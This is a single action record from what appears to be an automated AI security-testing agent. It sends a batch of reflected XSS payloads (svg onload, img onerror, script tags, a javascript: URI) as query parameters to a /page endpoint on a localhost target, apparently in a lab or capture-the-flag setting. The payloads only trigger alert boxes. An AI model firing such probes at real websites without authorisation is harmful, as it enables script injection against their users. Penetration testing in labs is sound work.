# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when response echoes unencoded XSS payload in text/html body","directly_call_identifier":"page_path_xss_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32786","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":8192,"method":"GET","paths":"/page","query-params":"input=\u003csvg/onload=alert('XSS')\u003e\u0026name=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e\u0026msg=javascript:alert('XSS')\u0026q=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026search=\u003cbody onload=alert('XSS')\u003e","redirect-times":3,"timeout":10},"next_movements":[{"content":"对/page路径批量注入含XSS的反射型Payload并检查回显","id":"page_xss_param_fuzz","op":"doing"}]}
```

